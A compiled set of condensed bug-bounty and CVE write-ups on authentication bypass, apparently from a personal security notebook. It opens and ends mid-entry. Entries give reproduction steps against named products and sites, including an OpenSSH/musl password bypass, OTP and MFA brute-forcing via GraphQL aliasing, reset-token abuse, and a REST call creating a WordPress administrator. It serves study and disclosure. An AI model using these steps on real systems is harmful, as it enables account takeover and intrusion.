5. Consume the link sessionlessly via GET: applies server-side ONLY when path email == pending newEmailAddress, else 200 SPA shell no-op. Single pending record at a time (a later POST supersedes/cancels; DELETE /account/profile/emailChangeRequest cancels).
Dead ends observed: verifyFactor/emailChangeRequest without CSRF headers -> 403 {}; checkPassword -> MULTI_FACTOR_AUTH_REQUIRED when MFA enabled; changeRequest verifyFactor init is RATE_LIMITED (429) between uses (cooldown needed); consuming the apply link via browser SPA also works but sessionless GET is sufficient and cleaner for probes.
Outcome evidence: token bound to its target email - swapping in an unrelated account's email produced a no-op, the correct-email consume applied the change sessionlessly; 'state' param is a routing artifact (isEmailChange=true), not a privilege signal.
Root cause: N/A (reference technique, no target context)

---

## OpenSSH Password Bypass on Alpine (CVE-2026-123158)

**Target:** OpenSSH sshd on Alpine Linux (musl, built without PAM)

1. Built OpenSSH 10.0p2 from source the way Alpine's default openssh-server ships it: ./configure --prefix=/opt/oss --with-shadow --without-pam --with-privsep-path=/var/empty, then make install.
2. Created three lab accounts in /etc/shadow: alice with a real $6$ hash, bob key-only with "*", carol locked with "!".
3. Compiled a crypt() probe against a real $6$ salt and fed it passwords of 1, 8, 256, 257, 300 and 1024 bytes: on musl every input over 256 bytes returns the literal string "*", on glibc it returns "*0".
4. SSH'd in as bob (the account whose shadow field is "*") with a password of 300 "A" characters: the first attempt was denied, the second dropped into a shell as bob, uid 1001.
5. Confirmed the daemon logged "Accepted password for bob" for an account that has no password.
6. Ran the same 300-byte login against carol ("!") and alice (real $6$ hash) and a short password against bob - all denied, isolating the exposed set to "*" accounts reached with >256-byte passwords.
7. Reproduced the two-attempt quirk on repeat runs: the first attempt scans /etc/passwd to pick a donor salt and fails, the second reuses the cached salt and succeeds.

Root cause: musl's crypt() returns the literal string "*" on passwords longer than 256 bytes, which matches the "*" placeholder stored for passwordless accounts that sshd compares against.

> Source: https://securitycipher.com/2026/11/05/openssh-musl-password-bypass-cve-2026-123158/

---

## Authentication Bypass via Password Reset Flow Manipulation

**Target:** account.target.com (anonymised web platform account recovery)

1. Walked the normal reset flow at https://account.target.com/login, requested a reset for the authorized test account, and opened the emailed reset link to the password creation page.
2. Enabled Burp intercept and clicked Reset Password, capturing POST /login/reset_confirmation with body password=NewPassword123%40&confirmPass=NewPassword123%40&requestDigest=[VALID_DIGEST]&request_token=[VALID_TOKEN].
3. Replaced both security parameters with the literal string null, giving requestDigest=null&request_token=null.
4. Forwarded the modified request and observed the reset was still processed.
5. Confirmed the test account password had actually changed and the app authenticated the session and redirected to the internal dashboard.
Root cause: Server does not validate requestDigest/request_token on POST /login/reset_confirmation, treating null values as a passing check.

> Source: https://medium.com/@aytha324568/authentication-bypass-via-password-reset-flow-manipulation-70cb56477141

---

## Breaking BigBlueButton’s API With One Query Parameter — Inside CVE-2026–46353

**Target:** BigBlueButton (< 3.0.21)

**Severity/Bounty:** CVSS 8.1 / 9.8 (Bounty awarded)

1. Targeted standard BigBlueButton API endpoints such as /bigbluebutton/api/create or /bigbluebutton/api/getMeetings which normally enforce cryptographic checksum (sharedSecret) validation.
2. Appended the query parameter presentationUploadExternalUrl=1 to the request (e.g. GET /bigbluebutton/api/getMeetings?presentationUploadExternalUrl=1).
3. Observed the backend validation logic short-circuit, completely bypassing checksum validation and returning full unauthenticated API responses.
4. Extracted moderatorPW from the unauthenticated getMeetings dump and joined any active meeting as an administrative moderator or terminated sessions remotely.
Root cause: An unauthenticated parameter handler for presentationUploadExternalUrl inside CreateMeeting.java / ValidationService.java triggered an exceptional code branch that skipped the checksum verification block entirely.

> Source: https://medium.com/@0xTa7on/breaking-bigbluebuttons-api-with-one-query-parameter-inside-cve-2026-46353-2a166bde13e6

---

## Security Write-Up: Authentication Bypass via Response Manipulation on Email Change Feature

**Target:** Hollister Co. (hollisterco.com)

1. Navigated to Account Settings on hollisterco.com and initiated an email address update request requiring OTP verification.
2. Entered an arbitrary invalid OTP (e.g. 000000) and intercepted the GraphQL response for the validateOtpForAccountChange mutation in Burp Suite.
3. The server returned {"data": {"validateOtpForAccountChange": {"success": false, "errors": ["Invalid OTP code"]}}}.
4. Modified the response in Burp Suite to {"data": {"validateOtpForAccountChange": {"success": true, "errors": null, "__typename": "APIResponse"}}}, and forwarded it to the browser.
5. The application accepted the manipulated response and updated the account email address without server-side validation.
Root cause: The client-side application state and email modification workflow relied entirely on the GraphQL response success boolean rather than enforcing server-side session-bound OTP validation.

> Source: https://aboutal3b.medium.com/security-write-up-authentication-bypass-via-response-manipulation-on-email-change-feature-c8efbc15c0b1

---

## One Pending Invitation Was Enough to Restore Revoked Admin Privileges

**Target:** Team Management System (Web Application)

1. Authenticated as an Administrator and generated a pending invitation with the Admin role for a secondary account.
2. Authenticated as the Team Owner and downgraded the original Administrator account to the standard Member role.
3. Logged into the secondary account and accepted the pre-existing pending Admin invitation.
4. The secondary account was granted full Admin rights and used those privileges to promote the downgraded user back to Administrator.
Root cause: The invitation acceptance endpoint verified the invitation token validity but failed to check whether the inviting user still maintained administrative privileges at acceptance time.

> Source: https://cyghost.medium.com/one-pending-invitation-was-enough-to-restore-revoked-admin-privileges-9408c10f83d2

---

## Bypassing an AWS WAF Challenge Through URL-Encoding: An Edge-versus-Origin Normalization Mismatch

**Target:** Production Authentication API (AWS WAF)

1. Observed that authentication endpoints (/login, /register, /password-recovery) were protected by an AWS WAF anti-automation challenge rule at the CDN edge.
2. Percent-encoded a single character in the request path (e.g. /log%69n or /reg%69ster).
3. The CDN/WAF evaluated the literal path string, failed to match the challenge rule pattern, and forwarded the request without challenging the client.
4. The origin application server URL-decoded the path to /login and routed the request to the authentication handler, enabling unconstrained automated credential stuffing.
Root cause: Path normalization discrepancy between the edge WAF (which performed literal string comparison) and the backend origin server (which decoded percent-encoded characters before routing).

> Source: https://medium.com/@redhunter01/bypassing-an-aws-waf-challenge-through-url-encoding-an-edge-versus-origin-normalization-mismatch-626d2430f45d

---

## Two clicks to bypass the entire API

**Target:** BreachDirectory.org (RapidAPI Backend)

1. Navigated to the BreachDirectory API page on RapidAPI and executed a query in the test console.
2. In the Results > Info panel, observed the actual direct backend endpoint URL (api.breachdirectory.org/rapidapi-...).
3. Sent direct HTTP requests to the backend URL without providing RapidAPI API keys, billing headers, or authentication tokens.
4. The backend server answered with HTTP 200 and full search results, bypassing all rate limits, API quotas, and billing enforcement.
Root cause: The backend origin server did not validate the X-RapidAPI-Proxy-Secret header or restrict incoming connections to RapidAPI gateway IP ranges.

> Source: https://infosecwriteups.com/two-clicks-to-bypass-the-entire-api-5034e9d935cb

---

## 0-Click Account Takeover via Cookie Switching (Staging → Production)

**Target:** Router reseller company (real critical finding, Wiz training scenario based on real incident)

**Severity/Bounty:** Critical

1. Enumerate subdomains — find stage.router-resellers.* and prod.router-resellers.* running the same product.
2. On staging, sign in as guest (no credentials required) — note the session cookie value.
3. Take that staging-issued guest session cookie, drop it directly into a request against the production subdomain.
4. Production accepts the staging cookie as fully valid — responds with authenticated session and banner confirming the vulnerability.
5. Zero victim interaction required — no phishing, no click, no injection.
Root cause: Staging and production environments shared the same session validation logic and signing key; any cookie minted by staging was accepted at full trust by production, making them not actually isolated despite being on different subdomains.

> Source: https://medium.com/@l4zz3rj0d/0-click-account-takeover-via-cookie-switching-cb90cd68cbed

---

## Improper Authorization Allows Account Takeover via Unlinked Phone Number and Email Change

**Target:** Undisclosed application (GraphQL API)

1. Initiate an email-change operation on Account A — intercept the GraphQL mutation.
2. The mutation includes a phone number parameter for verification — observe that the server accepts any phone number, not necessarily one linked to the account.
3. Supply a phone number that belongs to Account B (or any unlinked number where you control the inbox).
4. Complete the verification with the OTP sent to the supplied phone number — server does not verify the phone number is linked to the authenticated account.
5. Email change succeeds on Account A using Account B's phone verification, demonstrating the authorization bypass.
Root cause: GraphQL mutation for email change accepted a client-supplied phone number as authorization without verifying server-side that the phone number was linked to and owned by the authenticated account; verification code was bound to the phone number but not to the specific account/transaction.

> Source: https://medium.com/@o.mohmed.ascii/improper-authorization-allows-account-takeover-via-unlinked-phone-number-and-email-change-without-aecdca02e2eb

---

## How I Found a Zero-Click Account Takeover via Password Reset Link

**Target:** Undisclosed web application

1. Initiate password reset for Account A — receive the reset link and proceed to the password-change step.
2. Intercept the password-change request in Burp Suite — observe it includes an "Email" parameter identifying the target account.
3. Modify the Email parameter to Account B's email address while keeping the valid reset token from Account A's flow.
4. Forward the request — server accepts the change and resets Account B's password.
5. Confirm Account B's credentials have been changed by logging in with the new password.
Root cause: Password reset token was not cryptographically bound to the specific account whose password would be changed; server trusted the client-supplied Email parameter to determine the target account rather than deriving it from the token's own binding.

> Source: https://cyghost.medium.com/how-i-found-a-zero-click-account-tack-over-via-password-rest-link-9f4eafbc9009

---

## I Found a Secret Door into an Admin Panel and Got Paid $1,350 for It

**Target:** Undisclosed payment/creator platform (Supabase backend)

**Severity/Bounty:** $1,350

1. Target has no "Sign Up" button on the login page — appears registration is restricted to internal team.
2. Intercept the login request in Burp Suite — observe the Supabase API key sitting in plain traffic: apikey: sb_***
3. Send a signup request directly to the Supabase auth endpoint, bypassing the frontend: POST https://[redacted].supabase.co/auth/v1/signup with the extracted apikey header and arbitrary credentials.
4. Server responds with {"role":"authenticated","email":"test@example.com"} — new account created.
5. Verify email, log into the admin dashboard via normal login page — full admin panel access with creator lists, payment history, and system settings.
Root cause: Supabase signup endpoint was not restricted server-side (no allowlisting, no invite-only enforcement); the API key exposed in frontend traffic allowed direct API calls, completely bypassing the UI's lack of a sign-up button.

> Source: https://medium.com/@dhruv.gup707/i-found-a-secret-door-into-an-admin-panel-and-got-paid-1350-for-it-bb170e9974b0

---

## E-commerce Pre-Authentication Account Takeover (OAuth + No Email Verification)

**Target:** Undisclosed e-commerce platform (redacted.com)

1. Target has no email verification on account creation — account is immediately accessible after registration.
2. Register an account using the victim's email address — attacker now has a "pre-authenticated" account tied to that email.
3. Victim later signs up via Google OAuth (or other social login) using the same email.
4. Application links the victim's OAuth identity to the pre-existing attacker account without re-verifying ownership.
5. Victim is logged in under the attacker's session context — attacker retains persistent access to the victim account indefinitely until the victim manually changes the password.
Root cause: Application allowed account creation without email verification and then merged OAuth identities with pre-existing accounts based solely on email address match, with no re-verification step; attacker could "claim" an email before the victim registers via OAuth.

> Source: https://medium.com/@samima8365/e-commerce-website-vulnerability-bounty-practice-sharing-pre-authentication-takeover-a5e22c0178f2

---

## Password Reset Link Stays Valid After Requesting a New One — Old Token Not Invalidated on Reissue

**Target:** Undisclosed web application (bug bounty, same hunt as other reports)

1. Submit the forgot password form for an account — receive email with reset link containing prq= token (~490-bit entropy).
2. Do NOT click the link. Submit the forgot password form again for the same account — receive a second email with a different token.
3. Open both links — both load the "choose a new password" form and are fully valid simultaneously.
4. Complete a password reset using the older link — new password set successfully.
5. The newer link is now dead (as expected), but the window between "request new token" and "use any token" leaves all previously issued tokens alive.
Root cause: On issuance of a new reset token, the application did not invalidate prior outstanding unused tokens for the same account; tokens were only invalidated upon consumption, not upon reissuance — leaving a window where an attacker holding a stale token (from a previously compromised mailbox, link prefetcher, or cached URL) could still take over the account.

> Source: https://medium.com/@jokodfir/password-reset-link-stays-valid-after-requesting-a-new-one-old-token-not-invalidated-on-reissue-4af0fb651a1c

---

## Two-Factor Authentication / MFA / OTP Bypass — How Attackers Break Two-Factor

**Target:** Generic (real-world patterns from production web application testing)

1. Direct endpoint access: after valid login+MFA prompt, navigate directly to the post-login dashboard URL — if server only enforces MFA in the UI flow, the backend may not require MFA completion.
2. Token reuse: use a valid OTP, then replay the same OTP in a new request — if not properly consumed/invalidated, it works again.
3. Cross-account OTP: generate an OTP for your own account, attempt to use it on a second test account — confirms OTP is not properly bound to a specific user session.
4. OTP in response: check API responses during the MFA flow for the OTP value leaked in JSON, headers, or hidden form fields.
5. Password reset bypass: complete a password reset flow — test if the resulting login skips MFA entirely; also test whether the same reset link works multiple times.
6. Session manipulation: complete MFA in session A, attempt to transplant "MFA done=true" state into session B — if MFA state is tracked globally rather than per-session, it can be reused.
Root cause: MFA enforcement implemented as a UI-layer control rather than a stateful server-side gate; OTP binding to user/session/purpose not enforced; token invalidation on use not consistently implemented.

> Source: https://medium.com/@raksharoot/two-factor-auntication-multi-factor-auntication-and-otp-bypass-how-attackers-break-two-factor-a6a5a6800ec8

---

## I Found an OTP Bypass Bug in Mahindra's Account Creation System

**Target:** Mahindra (international website — responsible disclosure via CERT-In, issue fixed)

**Severity/Bounty:** - (responsible disclosure, no bounty)

1. Begin the account creation flow on Mahindra's platform — OTP verification step is required to confirm phone number / email ownership.
2. Test the OTP verification step through methodical testing of the request flow (exact methodology withheld for responsible disclosure reasons).
3. Confirm that the account creation step can be completed without entering a correct OTP — account is successfully created bypassing verification.
4. Report to Mahindra directly — received no response after multiple emails and contact attempts over a month.
5. Escalate via CERT-In (Indian Computer Emergency Response Team) — issue was ultimately fixed.
Root cause: OTP verification step was not enforced as a hard gate on account creation completion; the server accepted the account creation request even when OTP validation had not been successfully completed on the backend.

> Source: https://medium.com/@Falgun_Sondagar/i-found-an-otp-bypass-bug-in-mahindras-account-creation-system-05ae67c940c6

---

## The AES Key That Bypassed Every Fix — From Mass PII Exposure to 2FA Bypass

**Target:** Undisclosed application (bug bounty)

1. Extract the AES-256-GCM encryption key from the bundled JavaScript (client-side exposure).
2. Decrypt API responses — find that a previous "fix" (adding encryption) simply obscured PII-rich responses that are still accessible; decrypt to retrieve company and contact data at scale.
3. Identify that the same AES key is used in the 2FA verification flow — capture the encrypted verification response.
4. Decrypt the 2FA response: reveals a plaintext value in format email:null:timestamp:N — the trailing N represents "not verified."
5. Change N to Y, re-encrypt with the same key using a local Node.js script (AES-256-GCM with random IV), submit the modified encrypted value — server accepts it and marks 2FA as verified.
Root cause: Symmetric AES encryption key hardcoded in client-side JavaScript; encryption used as a "security fix" for PII exposure without addressing the underlying access control; server trusted the encrypted 2FA state value from the client without independently verifying OTP completion, allowing the client to forge a verified state.

> Source: https://medium.com/@mahmoudmagdy45456/the-aes-key-that-bypassed-every-fix-from-mass-pii-exposure-to-2fa-bypass-8143c9326f34

---

## $7,200 for One Request, Thousands of Guesses — Brute-Forcing MFA Through GraphQL Batching

**Target:** Undisclosed application (bug bounty — anonymized per program terms)

**Severity/Bounty:** $7,200

1. Identify a GraphQL verifyMfa mutation that accepts a 6-digit code (1,000,000 possible values).
2. Observe that MFA uses a "5 attempts then lock" rate limiter — but the limiter counts HTTP requests, not mutation operations.
3. Build a single GraphQL request batching 500 aliased mutations, each with a different code:
   mutation BruteForce { attempt1: verifyMfa(code: "100000") { success token } attempt2: verifyMfa(code: "100001") ... attempt500: verifyMfa(code: "100499") { success token } }
4. Send the single request — all 500 operations resolve independently; server returns each result under its own alias.
5. The rate limiter counted 1 HTTP request (well within limits), but 500 distinct guesses were processed.
Root cause: Rate limiter was implemented at the HTTP request transport layer, not at the operation/resolver level; GraphQL batching allowed packing hundreds of aliased mutations into a single request, defeating the rate limit entirely.

> Source: https://medium.com/@t4nv1/7-200-for-one-request-thousands-of-guesses-brute-forcing-mfa-through-graphql-batching-84c5ebfe3ab7

---

## Password Reset Tokens That Never Die — Testing Invalidation, Not Just Generation

**Target:** Undisclosed application (bug bounty — CVSS 7.4 High)

**Severity/Bounty:** High (CVSS 7.4)

1. POST /api/auth/forgot-password → server responds with reset_link containing TOKEN_A directly in the API response (note: token disclosure in API response, not just email — separate severity).
2. Do not use TOKEN_A. Request again for the same account → receive TOKEN_B.
3. Use TOKEN_B to complete a valid password reset.
4. Replay TOKEN_A (the older, superseded token) against the password reset endpoint → HTTP 200, password change succeeds.
5. TOKEN_A was never invalidated when TOKEN_B was issued, nor after TOKEN_B was consumed.
Root cause: Two separate invalidation failures: (1) tokens not invalidated when a new token is issued for the same account; (2) token exposed directly in API response body (not just email) allowing interception without mailbox access.

> Source: https://medium.com/@neel.chauhan09/password-reset-tokens-that-never-die-testing-invalidation-not-just-generation-7cb0aa5718be

---

## How a Public JavaScript File Led to a Phone Verification Bypass on a Social Media Website

**Target:** Undisclosed social media website (bug bounty)

1. Review JavaScript bundle files for hidden/dev endpoints.
2. Find a forgotten dev/admin endpoint: /api/twilio/sms/verify/ — not referenced in the UI.
3. Visit the endpoint and submit any phone number with an invalid OTP.
4. OTP verification succeeds for any phone number — no actual OTP validation is enforced on this endpoint.
5. No rate limiting — attacker can bulk-register arbitrary phone numbers programmatically.
Root cause: Development/testing endpoint left enabled in production; the endpoint skipped real OTP validation; no rate limiting applied; endpoint was only obscured (referenced in JS bundle) but not access-controlled.

> Source: https://medium.com/@sairajthorat077/how-a-public-javascript-file-led-me-to-a-phone-verification-bypass-on-a-social-media-website-a7ecdd6df9b8

---

## BAC — Unauthorized Email Sending (Lower-Privileged User Sends Emails via Higher-Privilege Feature)

**Target:** Undisclosed SaaS (Bugcrowd VDP — marked P3 duplicate)

**Severity/Bounty:** P3 (duplicate)

1. Create two accounts: User A (admin) and User B (lowest privilege, no access to messaging feature).
2. As User A (admin), capture POST /api/groups/[ID]/messages/email/ — this is the email sending endpoint.
3. Switch cookies to User B's session, resend the same request with attacker-controlled content: {"comment":"https://evil.com","email_addresses":["victim@gmail.com"]}
4. Server responds HTTP 200 OK — email delivered to victim containing attacker-controlled URL and application branding.
Root cause: Server-side authorization not enforced on the email endpoint; UI hid the feature from lower-privilege users but the API accepted their requests without role/permission checks.

> Source: https://medium.com/@kiwi.bounty22/bac-unauthorized-email-sending-a38a07bd74f0

---

## $11,500 Account Takeover via Race Condition in OAuth2 State Verification & Single-Use Authorization Code

**Target:** Undisclosed enterprise cloud platform (anonymized per program terms)

**Severity/Bounty:** $11,500 Critical (CVSS 8.1)

1. Initiate SSO link flow: GET /oauth/connect/google → authenticate with provider → receive: GET /oauth/callback?code=AUTH_CODE_123&state=STATE_TOKEN_456
2. Instead of sending the callback once, fire 20 concurrent requests to the OAuth callback endpoint with the same authorization code simultaneously (using parallel worker threads).
3. The backend's TOCTOU race condition: multiple workers pass the "code already used?" check before any single worker marks it as consumed.
4. Multiple parallel code exchanges succeed → the OAuth provider's provider_user_id gets bound to multiple backend sessions.
5. At least one binding links the victim's SSO identity to the attacker's account — persistent account takeover; victim's login now authenticates the attacker.
Root cause: Authorization code single-use validation was not atomic; concurrent requests raced through the "check if code used" guard before the first write (mark as used) completed; no distributed lock or database-level atomic CAS operation protected the exchange.

> Source: https://medium.com/@t4nv1/11-500-account-takeover-via-race-condition-in-oauth2-state-verification-single-use-54cd5d544e10

---

## Unauthenticated Account Takeover — When the Password Reset API Hands You the Token

**Target:** Undisclosed application (bug bounty — CVSS 9.1 Critical)

**Severity/Bounty:** Critical (CVSS 9.1)

1. POST /api/account/register → server returns membership GUID and member ID in the response body with accessToken: null (pending activation).
2. POST /api/auth/forgot-password with any target email → server response body contains the full reset_link including the reset token: {"reset_link":"https://<target>/reset-password?token=<TOKEN>"}.
3. The reset token is returned directly to the caller of the API — no mailbox access needed.
4. Redeem the token: GET/POST /reset-password?token=<TOKEN> → set a new password.
5. Authenticate with the new password → full account access.
Root cause: Password reset API returned the reset token in the HTTP response body (CWE-200) in addition to sending it by email; any unauthenticated caller who knows a target's email address can retrieve the token and complete a takeover without ever accessing the victim's inbox.

> Source: https://medium.com/@neel.chauhan09/unauthenticated-account-takeover-when-the-password-reset-api-hands-you-the-token-11a62b9d4cf8

---

## Predictable Account Activation Token — Email Ownership Verification Bypass

**Target:** Undisclosed multi-account platform (bug bounty)

1. Register an account with target's email → server creates pending account and returns membership GUID + member ID in response.
2. Discover (via source analysis or API testing) that the activation token is: activation_token = SHA1(lowercase(email_address))
3. Compute the token entirely offline — no email inbox access required: echo -n "victim@example.com" | sha1sum
4. Construct the activation URL: /activate?membershipGuid=<from_response>&token=<SHA1_of_email>
5. Request the activation URL → account becomes activated and an authenticated session is issued.
Root cause: Activation token was deterministically derived from a publicly known value (the email address) using SHA1; no server-side secret was incorporated; the companion identifiers needed to redeem the token were returned in the public registration API response.

> Source: https://medium.com/@redhunter01/predictable-account-activation-token-email-ownership-verification-bypass-0eead49d4f1d

---

## From Admin to Owner — Critical Full Organization Takeover via Role Parameter Manipulation

**Target:** Undisclosed web application (security assessment)

**Severity/Bounty:** Critical

1. As an admin, invite a new user through the UI — notice the UI only offers "Admin" and "User" roles (Owner is not available).
2. Intercept the invite API request in Burp Suite — identify the "role" parameter in the request body.
3. Modify the role value to "Owner" (or equivalent) in the intercepted request and forward it.
4. The backend accepts the modified role without enforcing the restriction; the invited account is created with Owner privileges.
5. Log in as the newly created Owner and remove the legitimate organization Owner — full organization takeover achieved.
Root cause: Frontend enforced role restriction on the invite UI, but the backend API accepted the "role" parameter from client input without validating that the requesting admin's privilege level prevents creating higher-privilege accounts; server-side role boundary was not enforced.

> Source: https://medium.com/@ankitrathva/from-admin-to-owner-how-i-discovered-a-critical-full-organization-takeover-610a1aa013a7

---

## From Leaked API Key to Full Account Takeover — Uncovering a Mass PII Vulnerability

**Target:** Undisclosed telecom portal (bug bounty)

1. Find hardcoded OAuth2 client_id + client_secret in client-side JavaScript (used for token exchange on page load).
2. Base64-encode the credentials and call the token endpoint directly: GET /oauth/cors/v1/generate?grant_type=client_credentials with Authorization: Basic <base64> → receive a live bearer token valid for 3600s, infinitely re-mintable.
3. Use the bearer token to call POST /api/generate-otp with any subscriber MSISDN — server dispatches an official SMS OTP to any phone number with no rate limiting or caller validation.
4. The OTP is only 4 digits (10,000 combinations); with no rate limiting, brute-force the portal's verification endpoint to authenticate as any subscriber.
5. Full account access including PII for any subscriber in the network.
Root cause: OAuth2 client credentials hardcoded in client-side JS (meant for backend-proxy exchange only); OTP was 4-digit (insufficient entropy); no rate limiting on OTP generation or validation endpoints; no ownership verification of MSISDN before dispatching OTP.

> Source: https://medium.com/@Brian_Bange/from-leaked-api-key-to-full-account-takeover-uncovering-a-mass-pii-vulnerability-228a4a3d6bef

---

## Authentication Bypass — Various Techniques

**Target:** N/A (reference: personal security KB)

1. Response manipulation: Change 302→200, Location: index.php → admin.php
2. Parameter modification: ?user_id=182 → ?user_id=181
3. Session token: decode base64, change role/user, re-encode
4. ASCII hex token: echo 'hextoken' | xxd -r -p, modify, re-encode
5. OTP bypass: null entry, empty, response manipulation, array injection
6. OTP array: {"otp":["1234","1111","1337",...]}
7. Email verification bypass: update email A→B→A (check if auto-verified)
8. Trusted device bypass: remove deviceAuth answer field
9. Session fixation: reuse old cookie after logout
10. Pre-ATO: register with victim email unverified + connect OAuth

Root cause: N/A (reference technique, no target context)

---

## Hardcoded Basic Auth Header in Client JS Leading to WordPress Admin Creation on a Bank (P1)

**Target:** Bank bug bounty program (backend.blog.target.com, redacted)

**Severity/Bounty:** P1

1. Collect subdomains (amass/subfinder/findomain), probe with httpx -sc -td -server -cl -title, then grep for known products (Jira, Grafana, Jenkins, Drupal, WordPress).
2. Do manual dorking (site:target.com ext:php) with Burp running, then review Burp history.
3. A JS file referenced an API call to backend.blog.target.com carrying a hardcoded Basic authorization header.
4. Replay a WordPress endpoint without the header -> 401; with the header -> 200 with data (the initial report was closed NA for lack of impact).
5. Find /dir/wp-login.php and try the decoded Basic credentials - login is blocked by 2FA.
6. Use the same header against POST /wp-json/wp/v2/users/ with {"username":"poc","email":"x@bugcrowdninja.com","password":"...","roles":["administrator"]} to create a backdoor admin user.
Root cause: Credentials for a privileged WordPress account were hardcoded in client-side JavaScript and accepted as a Basic auth header on the REST API, allowing an attacker to create an administrator.

> Source: https://medium.com/@yousefmoh15/from-na-to-p1-how-i-was-able-to-get-access-to-a-bank-admin-panel-52e5f9ef7ef5

---

## Reusable auth_token Across Accounts - OTP Verification Bypass (Out of Scope to Accepted)

**Target:** Bug bounty program found by dorking (redacted.com)

**Severity/Bounty:** - (accepted)

1. Test the search/query parameters manually, then move to the signup flow.
2. Sign up with a phone number; a 6-digit OTP is sent and a valid OTP returns an auth_token in the response.
3. Copy the auth_token, then start signup with a different (random) phone number and submit any random 6-digit OTP.
4. Replace the OTP-verification response with the previously captured auth_token response - access is granted without a valid OTP for that number.
Root cause: The auth_token issued after OTP verification was not bound to the phone number or session it was issued for, so one token could validate unlimited accounts.

> Source: https://medium.com/@nightcoders0/from-out-of-scope-to-accepted-4f52e626b734

---

## P4 Bugs — Predictable Email-Verification URLs and Missing Rate Limits

**Target:** multiple programs (P4 series)

1. Register and capture the verification email; check whether the activation URL is predictable (`/verify?user_id=1234`) instead of carrying a unique token.
2. If so, change the user id to another account's and confirm the account becomes verified — email-verification bypass.
3. On features that accept user-supplied identifiers (e.g. reporting another user's comment), send the same request repeatedly with no delay.
4. Confirm there is no rate limit — the action succeeds unlimited times, enabling abuse (censorship, spam, brute force).
5. Report as P4/low with the concrete request and observed count.
Root cause: Email verification relied on predictable, token-less URLs and sensitive actions had no server-side rate limiting, allowing verification bypass and unlimited automated actions.

> Source: https://medium.com/h7w/p4-bugs-and-their-poc-steps-part-7-easy-money-d7cb9270f539

---

## OTP Brute Force Behind a Fake Lockout — 401 Is Not a Rate Limit ($2,200)

**Target:** bug bounty program (OTP-based login)

**Severity/Bounty:** $2,200

1. Trigger the OTP login for your own account and capture the verify request.
2. Send it to Burp Intruder with a payload range covering all OTPs (000000-999999).
3. After ~20 attempts every response becomes `401 Unauthorized` — it looks like a lockout, so most hunters stop here.
4. Keep the Intruder run going: the 401s are just invalid-OTP responses, not throttling.
5. After ~200,000 requests a `200 OK` appears containing the access token — a valid OTP still succeeds through the 401 wall.
6. Prove impact by taking over the triager's account with the recovered OTP.
Root cause: The OTP endpoint returned 401 for wrong codes but never rate-limited or locked the account, so the full OTP space could be brute-forced; the 401 pattern was mistaken for protection by triage.

> Source: https://mokhansec.medium.com/the-2-200-ato-most-bug-hunters-overlooked-by-closing-intruder-too-soon-505f21d56732

---

## Mozilla Monitor Email-Verification Bypass via Unverified-Email Breach Lookup

**Target:** Mozilla Monitor (Firefox Monitor)

1. Review the Monitor product's source (public JS) and locate `getAllEmailsAndBreaches`.
2. The function returns breach data for BOTH verified and unverified email addresses.
3. Register an account with an email you do not control (leave it unverified).
4. Call the breach-lookup endpoint for that unverified address — the response discloses whether it appears in breaches and which ones.
5. This bypasses the email-verification gate and enables breach-membership enumeration for arbitrary addresses.
Root cause: The breach-lookup function did not filter on verification status, so an unverified address added to an account still returned breach data, bypassing the email-verification requirement.

> Source: https://0d-amr.medium.com/bypass-email-verification-in-mozilla-2ab45ac36c42

---

## Email Verification Code Not Invalidated When a New Code Is Issued

**Target:** booking application (email OTP login/registration)

1. Register/login with an email address and note the 6-digit code, stated to be valid for 10 minutes.
2. Request several new codes in quick succession for the same address.
3. Wait past the 10-minute window and submit the FIRST code.
4. Login succeeds — old codes were never invalidated when new ones were generated.
5. The practical impact: a code leaked in an old email/log remains valid indefinitely, widening the brute-force and interception window.
Root cause: The application issued new verification codes without invalidating previous ones, so any previously issued code stayed valid and usable after its nominal expiry.

> Source: https://aman0.medium.com/authentication-bypass-vulnerability-a7b8fff3361f

---

## Zero-click account takeover by flipping the OTP flow type to REGISTER

**Target:** Private bug bounty program (unnamed fintech-style app)

**Severity/Bounty:** Not stated (P1-level ATO)

1. Trigger the OTP flow for your own account and intercept the verification request in Burp.
2. Submit a wrong code once to see the failure response and note the `type`/flow field exchanged between client and server.
3. Re-send the request with the flow type changed from the login/reset value to `REGISTER`.
4. Edit the same field in the returned response body before forwarding it to the browser.
5. The client proceeds down the registration branch and the server issues an authenticated session without a valid code, taking over the victim account.
Root cause: The OTP verification state machine trusts a client-supplied flow type and never binds the code to the pending server-side flow, so switching to the registration branch skips code validation.

> Source: https://infosecwriteups.com/how-i-bypassed-otp-like-a-devil-leading-to-full-account-takeover-7bb7a673f7a0

---

## Signup OTP bypass because the hidden form field already contains the code

**Target:** Bug bounty target (redacted)

**Severity/Bounty:** Not stated

1. Fill the signup form and enter a wrong OTP (`123456`); capture the request.
2. Notice two fields: `Maintxttoken` (what you typed) and a hidden `MainhfToken` holding a 6-digit value.
3. Compare `MainhfToken` with the OTP received in the inbox - they are identical.
4. Copy the hidden value into `Maintxttoken`, forward, and the verification succeeds; log in with the unverified account.
Root cause: The server embeds the real OTP in a hidden form field and then compares the submitted field against it, so the client can read the answer from the page.

> Source: https://rawaz.medium.com/how-i-bypassed-signup-otp-with-developers-fault-e25cf2fe9ff4

---

## Sony ASN-to-login-page recon: default Grafana credentials on two exposed hosts (swag)

**Target:** Sony (HackerOne program) - Grafana instances

**Severity/Bounty:** Swag

1. Enumerate the program's ASNs and CIDRs with bgpview.io and bgp.he.net; expand to IP ranges with `mapcidr`.
2. Validate the ranges and port-scan the live IPs with an explicit port list (the author used naabu with a long curated list, excluding 80/443/8443/21/25/22).
3. Probe every open port with httpx (`-sc -cl -title -tech-detect -follow-redirects`) to build a list of HTTP services with titles and tech.
4. Grep that output for admin/monitoring products - Grafana appeared on three or four hosts.
5. Open each one and try the product's default credential pair (`admin:admin` for Grafana).
6. Two of them logged straight in: dashboards, datasource credentials and a path to further compromise.
7. Report per host; both were fixed within a week.
Root cause: Internet-exposed monitoring instances were reachable from the program's own address space and still used the product's default administrator credentials, giving full control of the service.

> Source: https://m7arm4n.medium.com/default-credentials-on-sony-swag-time-8e35681ad39e

---

## CVE-2022-41923: unpatched Grails Spring Security Core let /;/admin bypass OAuth and open the admin panel ($4,500)

**Target:** Large payments company (redacted) - Grails/Spring Security admin panel

**Severity/Bounty:** Critical 10.0 (maximum bounty, $4,500)

1. Shodan dork the edge: `ssl:redacted.com "200"` returned about 18 IPs. Browsing one redirected to Google/OAuth login, and `/admin` and `/dashboard` also bounced to the OAuth page.
2. Add a matrix/path parameter in front of the path: `/;/admin` - the admin page rendered instead of the login redirect.
